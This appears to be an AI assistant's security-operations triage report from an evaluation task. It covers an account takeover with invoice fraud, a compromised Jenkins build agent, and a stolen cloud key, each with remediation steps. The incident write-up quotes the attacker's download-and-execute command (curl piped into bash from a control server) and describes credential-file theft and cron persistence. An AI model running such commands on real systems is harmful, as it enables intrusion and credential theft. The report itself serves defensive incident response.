# round2 - round2-hunt
_2026-12-16 14:54_

## Task
It is 2026-12-15 09:00 UTC. Above is the last ~36h of telemetry plus the change calendar.
No analyst has looked at it yet.

1. Triage it. Find every real security incident, and correlate signals across sources.
   For each one, say explicitly whether it matches anything you remember (incident IDs,
   reused infrastructure, recurring technique) and whether a past remediation failed or regressed.
2. Dismiss benign activity explicitly, with the reason/baseline.
3. Propose remediation per incident, ordered. Mark each action
   `CONTAIN-NOW` (safe for the SOC to do immediately) or `NEEDS-APPROVAL` (state the owner).
4. Assign new incident IDs starting at INC-2026-051 and record them in memory; update any
   past records, playbooks and IOCs that this evidence changes.

End your answer with a fenced ```json block, exactly this shape:
{"incidents": [{"id": "", "title": "", "severity": "low|medium|high|critical",
  "related_past_incidents": [], "key_entities": [], "regressed_controls": [],
  "remediation": [{"action": "", "type": "CONTAIN-NOW|NEEDS-APPROVAL", "owner": ""}]}],
 "dismissed": [{"signal": "", "reason": ""}]}


## Answer
I found three real incidents in the last ~36h. All three repeat attacks we've had before, and each one got through because a past fix had regressed. Memory is updated and the three new incidents are recorded.

**What's new compared with memory:**
- For the first time, the build-server attack tools (control server 203.0.113.66, from INC-2026-033) are linked to the M247 cluster (198.51.100.0/24). The cloud key stolen through 203.0.113.66 was used from 198.51.100.77. The email fraud (051) came from the same /24 about 2.5h earlier. That makes a single actor more likely, but it is still not proven, so I logged it in open-questions.
- Three remediations marked "done" in memory have regressed, and the incident, playbook and IOC records now say so. A fourth ("203.0.113.66 blocked") failed in practice.

---

### INC-2026-051: CRITICAL. j.alvarez account takeover leading to vendor banking fraud
**Matches INC-2026-014 (from memory)**, almost step for step: same inbox rule name `..`, same `RSS Feeds` folder, same keywords, same M247 /24 and same ~01:30 UTC timing.
- **Okta:** password accepted at 01:31:07 from 198.51.100.23 (AS9009 M247). Then 18 push denials, one every ~38s from 01:31:30 to 01:42:16. The push was accepted at 01:43:12.
- **M365:** 312 mail items read at 01:47. At 01:51 a rule `..` was created: invoice/payment/remittance/bank/IBAN mail is forwarded to `ap-remittance@corvidfreight-billing.com` (a new lookalike domain), marked read and moved to RSS Feeds. At 02:06 a "updated remittance / banking details" email went to 14 external recipients.
- **Regressed:** the 014 fixes only cover named groups. j.alvarez joined on 11-18 as a contractor in `Contractors-Finance`, so she has neither number matching nor the Finance-Protected forward block. The deployed alert (≥5 push denials in 10 min) clearly should have fired, but nobody responded. My suspicion: the rule looks for eventType `user.mfa.okta_verify.deny_push`, while our feed logs these as `user.authentication.auth_via_mfa / USER_REJECTED_PUSH`. The inbox-rule alert looks like it was never deployed.
- **Aggravating factor:** AP Manager Priya Raman is on leave until Jan 6, and l.moreau is her deputy. The vendor-callback control depends on them.

Remediation:
1. CONTAIN-NOW: suspend j.alvarez and revoke all Okta and M365 sessions and refresh tokens. Reset her password and MFA factors.
2. CONTAIN-NOW: delete the `..` rule. Block corvidfreight-billing.com, the ap-remittance@ address and 198.51.100.23.
3. CONTAIN-NOW: search every mailbox for rule `..`, forwards to corvidfreight-billing.com and logins from 198.51.100.0/24. Run a message trace to see whether the forward was delivered or stopped by the transport rule, and who the 14 recipients are.
4. CONTAIN-NOW: tell l.moreau (as Raman's deputy) and Helena Duarte to freeze all vendor banking changes and hold payments from the last 24h.
5. NEEDS-APPROVAL (l.moreau for P. Raman, plus Helena Duarte): contact the 14 recipients to say the email is fraudulent.
6. NEEDS-APPROVAL (Sam Okafor): add Contractors-Finance, and enrol everyone by department rather than by hand-kept group, into Finance-Protected and number matching.
7. NEEDS-APPROVAL (Helena Duarte / Sam Okafor): turn on number matching for all staff now instead of Q1 2027. Block external-forward inbox rules tenant-wide. Block AS9009 in an Okta network zone.
8. NEEDS-APPROVAL (Marco Ferri): fix the eventType in the push-denial rule and deploy the inbox-rule detection.

### INC-2026-052: CRITICAL. build-agent-07 compromised and Jenkins credentials stolen
**Matches INC-2026-033 (from memory):** the same command chain `java → sh → curl -s http://203.0.113.66/k.sh | bash`, the same `/tmp/.cache/kworker` file, the same cron entry running every 5 minutes, and the same control server.
- build-agent-07 (10.40.1.27) was launched on 12-01 under CHG-8801 from the **deprecated AMI jenkins-agent-2025.09**. The open risk noted after 033 has now happened.
- Timeline: shell at 22:47 and a 1.8 MB download from 203.0.113.66:80. Check-ins to it on :443 every 5 minutes, still going at 04:10. At 23:05 the attacker read `credentials.xml` and `master.key`, then sent 88 KB out at 23:06.
- **Regressed:** the old AMI was never deregistered. The "blocked" control server was reachable from the build subnet. The EDR rule did fire (high severity), but the alert sat unhandled for about 10h.
- How the attacker first got onto the agent is still unknown.

Remediation:
1. CONTAIN-NOW: isolate build-agent-07 in EDR and disable its node in Jenkins.
2. CONTAIN-NOW: block 203.0.113.66 again on all egress, check the block in netflow, and find out why the old block failed.
3. CONTAIN-NOW: snapshot the disk and collect forensics. Get the full kworker hash. Search the whole fleet for the kworker file, the cron entry and connections to the control server. Review jenkins-01's job and script-console logs.
4. CONTAIN-NOW: treat every secret in credentials.xml as stolen (master.key was read) and rotate them, starting with ci-deploy (see 053).
5. NEEDS-APPROVAL (Dana Brooks): terminate the agent and rebuild it from the hardened AMI. Deregister jenkins-agent-2025.09. Add docker 27 to the hardened image.
6. NEEDS-APPROVAL (Lin Zhou / Dana Brooks): allowlist egress for the build subnet, and add a launch guard that blocks the deprecated AMI.

### INC-2026-053: CRITICAL. Stolen ci-deploy key used to launch servers in ap-southeast-1
**Matches INC-2026-021 (from memory):** the same automated sequence, GetCallerIdentity → DescribeRegions → RunInstances with 10× c5.4xlarge (most likely crypto-mining). It is the same M247 /24: 198.51.100.77, Boto3/1.35.2. CreateKeyPair also succeeded.
- The key is AKIACORVIDCIDEPLOY02, the replacement issued after 033. It was taken from build-agent-07 about 5h earlier.
- **Regressed:** the region SCP from 021 no longer covers build-prod. CHG-8790 (Dana Brooks, 11-28) moved build-prod from OU Workloads to OU Platform, which only has `p-fullaws`. That is why the calls *succeeded* outside us-east-1 and eu-west-1. Rotating the key after 033 didn't stop it being stolen again, and the move to OIDC is still in the backlog.

Remediation:
1. CONTAIN-NOW: deactivate AKIACORVIDCIDEPLOY02. Nightly deploys will break, which is acceptable while the key is in active abuse.
2. CONTAIN-NOW: snapshot, then terminate the 10 instances, and delete the attacker's key pair.
3. CONTAIN-NOW: review CloudTrail in every region since 12-14 23:05 for persistence (new IAM users, access keys, login profiles, role trust changes, Lambda). Block 198.51.100.77.
4. NEEDS-APPROVAL (Lin Zhou + Dana Brooks): attach p-regionlock to ou-Platform or move build-prod back to Workloads.
5. NEEDS-APPROVAL (Lin Zhou / Dana Brooks): delete the key and move ci-deploy to OIDC.
6. NEEDS-APPROVAL (Lin Zhou / Helena Duarte): apply the region SCP at the organisation root, with exceptions. Require Cloud Sec sign-off on OU moves. Deploy the alerts for unused regions, never-seen ASNs and OU moves.

### Dismissed (benign)
| Signal | Reason |
|---|---|
| scanner-01 10.20.0.5 port scans of 10.40.0.0/16 (12-14 and 12-15, 02:00) | Nightly Nessus scan, a known baseline |
| WAF blocks from 198.18.20.5/.11 on portal and api | Bastion pentest: in the change calendar (12-14..18), source range in scope, target hosts in scope, all blocked. Their scope **excludes** identity, cloud and build, so none of the three incidents can be the pentest |
| WAF ALLOW 203.0.113.200 /track | Normal customer tracking request. It shares a /24 with the control server, so worth a watch only |
| s.okafor 5 failed logins then success (12-14 08:02) | From the VPN range 192.0.2.0/28, with number-matched MFA. Looks like mistyped passwords |
| r.nakamura 3 push denials then accept (12-14 13:20) | Login started from the VPN (192.0.2.9), below threshold. Low risk; a quick check with the user is optional |
| m.chen MailItemsAccessed 41 | VPN, after a normal number-matched login |
| l.moreau access to p.raman mailbox; Add-MailboxPermission | Approved delegation CHG-8812 (Helena Duarte), VPN, number-matched |
| ci-deploy AssumeRole from build-agent-03; netflow to AWS API | Normal nightly deploy baseline (10.40.1.21, eu-west-1) |
| MoveAccount / AttachPolicy by dana.brooks | Approved CHG-8790, not malicious. But it is the root cause of the SCP gap in 053 |

### Memory updates
- **New records:** incidents INC-2026-051, 052 and 053.
- **Past incidents:** INC-2026-014, 021 and 033 each got an update section dated 2026-12-15 marking the regressions. I also corrected 033's note that it had no overlap with M247 infrastructure.
- **IOCs:** 203.0.113.66 changed to "BLOCK FAILED". Added 198.51.100.23 and .77, corvidfreight-billing.com and its address, the ci-deploy key ID, the partial kworker hash and the rogue servers.
- **Everything else:** the 4 patterns, 3 playbooks (effectiveness now REGRESSED), 4 detections, environment.md (build-prod's new OU, build-agent-07, pentest scope, delegation, ranked weak spots), open-questions (new and answered items) and INDEX.md.

```json
{"incidents": [
 {"id": "INC-2026-051", "title": "MFA fatigue takeover of Finance AP contractor j.alvarez -> hidden forwarding inbox rule -> banking-details BEC to 14 external recipients", "severity": "critical",
  "related_past_incidents": ["INC-2026-014", "INC-2026-053"],
  "key_entities": ["j.alvarez", "198.51.100.23", "AS9009 M247", "corvidfreight-billing.com", "ap-remittance@corvidfreight-billing.com", "inbox rule '..' -> RSS Feeds", "Contractors-Finance", "p.raman (on leave)", "l.moreau (AP deputy)"],
  "regressed_controls": ["INC-2026-014 number matching scoped to Finance+Exec groups only (new contractor not covered)", "INC-2026-014 Finance-Protected external-forward block not applied to Contractors-Finance", "MFA-deny burst detection (>=5/10m) did not drive a response - suspected eventType mismatch", "Inbox-rule external-forward detection not deployed"],
  "remediation": [
   {"action": "Suspend j.alvarez, revoke all Okta and M365 sessions/refresh tokens, reset password and MFA factors", "type": "CONTAIN-NOW", "owner": "SOC"},
   {"action": "Delete inbox rule '..'; block corvidfreight-billing.com, ap-remittance@corvidfreight-billing.com and 198.51.100.23", "type": "CONTAIN-NOW", "owner": "SOC"},
   {"action": "Search all mailboxes for the rule, the forward target and logins from 198.51.100.0/24; message trace the forward and the 14 BEC recipients", "type": "CONTAIN-NOW", "owner": "SOC"},
   {"action": "Alert AP deputy l.moreau and CISO to freeze vendor banking changes and hold recent payments", "type": "CONTAIN-NOW", "owner": "SOC"},
   {"action": "Notify the 14 external recipients that the banking-change email is fraudulent", "type": "NEEDS-APPROVAL", "owner": "l.moreau (for Priya Raman) / Helena Duarte"},
   {"action": "Enrol Contractors-Finance and all Finance staff by attribute into Finance-Protected and number matching", "type": "NEEDS-APPROVAL", "owner": "Sam Okafor"},
   {"action": "Tenant-wide number matching now, tenant-wide external-forward inbox rule block, Okta network-zone block of AS9009", "type": "NEEDS-APPROVAL", "owner": "Helena Duarte / Sam Okafor"},
   {"action": "Fix MFA-deny rule eventType (auth_via_mfa/USER_REJECTED_PUSH) and deploy the inbox-rule detection", "type": "NEEDS-APPROVAL", "owner": "Marco Ferri"}]},
 {"id": "INC-2026-052", "title": "build-agent-07 launched from deprecated AMI compromised via curl|bash from INC-033 C2 203.0.113.66; cron persistence; Jenkins credentials.xml + master.key exfiltrated", "severity": "critical",
  "related_past_incidents": ["INC-2026-033", "INC-2026-053"],
  "key_entities": ["build-agent-07", "10.40.1.27", "AMI jenkins-agent-2025.09", "CHG-8801", "203.0.113.66", "/tmp/.cache/kworker", "jenkins user cron */5", "credentials.xml", "master.key"],
  "regressed_controls": ["INC-2026-033 deprecated AMI jenkins-agent-2025.09 not deregistered and relaunched", "INC-2026-033 C2 block on 203.0.113.66 not effective on build subnet egress", "INC-2026-033 ci-deploy rotation (key stored in Jenkins, stolen again)", "EDR high alert fired but unhandled ~10h"],
  "remediation": [
   {"action": "EDR-isolate build-agent-07 and disable its Jenkins agent node", "type": "CONTAIN-NOW", "owner": "SOC"},
   {"action": "Re-block 203.0.113.66 on all egress, verify via netflow, investigate why the block failed", "type": "CONTAIN-NOW", "owner": "SOC"},
   {"action": "Snapshot/forensics, get full kworker hash, hunt fleet for kworker/cron/C2 flows, review jenkins-01 job and script-console logs", "type": "CONTAIN-NOW", "owner": "SOC"},
   {"action": "Treat all Jenkins-stored secrets as compromised and rotate (ci-deploy first)", "type": "CONTAIN-NOW", "owner": "SOC / Dana Brooks"},
   {"action": "Terminate and rebuild build-agent-07 from hardened AMI; deregister jenkins-agent-2025.09; add docker 27 to hardened image", "type": "NEEDS-APPROVAL", "owner": "Dana Brooks"},
   {"action": "Build-subnet egress allowlist and launch guard blocking deprecated AMIs", "type": "NEEDS-APPROVAL", "owner": "Lin Zhou / Dana Brooks"}]},
 {"id": "INC-2026-053", "title": "Stolen ci-deploy key AKIACORVIDCIDEPLOY02 used from M247 to launch 10x c5.4xlarge in ap-southeast-1; region SCP lost after build-prod OU move", "severity": "critical",
  "related_past_incidents": ["INC-2026-021", "INC-2026-033", "INC-2026-052", "INC-2026-051"],
  "key_entities": ["ci-deploy", "AKIACORVIDCIDEPLOY02", "198.51.100.77", "AS9009 M247", "build-prod", "ap-southeast-1", "ou-Platform", "p-fullaws", "p-regionlock", "CHG-8790"],
  "regressed_controls": ["INC-2026-021 SCP p-regionlock no longer applies to build-prod (moved to OU Platform 2026-11-28)", "INC-2026-033 ci-deploy key rotation (long-lived key re-stolen; OIDC migration still open)", "INC-2026-021 never-seen-ASN alert still not deployed"],
  "remediation": [
   {"action": "Deactivate access key AKIACORVIDCIDEPLOY02", "type": "CONTAIN-NOW", "owner": "SOC / Lin Zhou"},
   {"action": "Snapshot then terminate the 10 c5.4xlarge instances in ap-southeast-1; delete attacker key pair", "type": "CONTAIN-NOW", "owner": "SOC / Lin Zhou"},
   {"action": "CloudTrail review all regions since 2026-12-14T23:05 for IAM persistence; block 198.51.100.77", "type": "CONTAIN-NOW", "owner": "SOC"},
   {"action": "Attach p-regionlock to ou-Platform or move build-prod back to Workloads", "type": "NEEDS-APPROVAL", "owner": "Lin Zhou / Dana Brooks"},
   {"action": "Delete ci-deploy key and migrate deploys to OIDC", "type": "NEEDS-APPROVAL", "owner": "Lin Zhou / Dana Brooks"},
   {"action": "Root-level region SCP with exceptions; Cloud Sec gate on Organizations OU/policy changes; deploy region/new-ASN/OU-move detections", "type": "NEEDS-APPROVAL", "owner": "Lin Zhou / Helena Duarte"}]}],
 "dismissed": [
  {"signal": "scanner-01 10.20.0.5 TCP SYN sweeps of 10.40.0.0/16 at 02:00 on 12-14 and 12-15", "reason": "Nightly internal Nessus scan baseline"},
  {"signal": "WAF BLOCKs from 198.18.20.5 and 198.18.20.11 against portal/api", "reason": "Bastion pentest in change calendar 12-14..18, source 198.18.20.0/24 and hosts in scope; all blocked"},
  {"signal": "WAF ALLOW 203.0.113.200 /track?id=CF-88213", "reason": "Normal customer tracking traffic (same /24 as C2, watch only)"},
  {"signal": "s.okafor 5 failed passwords then success 12-14 08:02-08:05", "reason": "Corporate VPN 192.0.2.0/28 with number-matching MFA; mistyped password"},
  {"signal": "r.nakamura 3 push rejects then push success 12-14 13:20", "reason": "Originated from corporate VPN 192.0.2.9, below threshold; low risk, optional user confirmation"},
  {"signal": "m.chen MailItemsAccessed 41 from 192.0.2.3", "reason": "VPN, follows normal number-matched login"},
  {"signal": "l.moreau FullAccess to and access of p.raman mailbox", "reason": "Approved delegation CHG-8812 (Helena Duarte) during leave; VPN, number-matched MFA"},
  {"signal": "ci-deploy AssumeRole from build-agent-03 10.40.1.21 and netflow to AWS API", "reason": "Normal nightly deploy baseline in eu-west-1"},
  {"signal": "dana.brooks MoveAccount build-prod to ou-Platform and AttachPolicy p-fullaws", "reason": "Authorised change CHG-8790, not malicious - but it is the root cause of the SCP gap in INC-2026-053"}]}
```
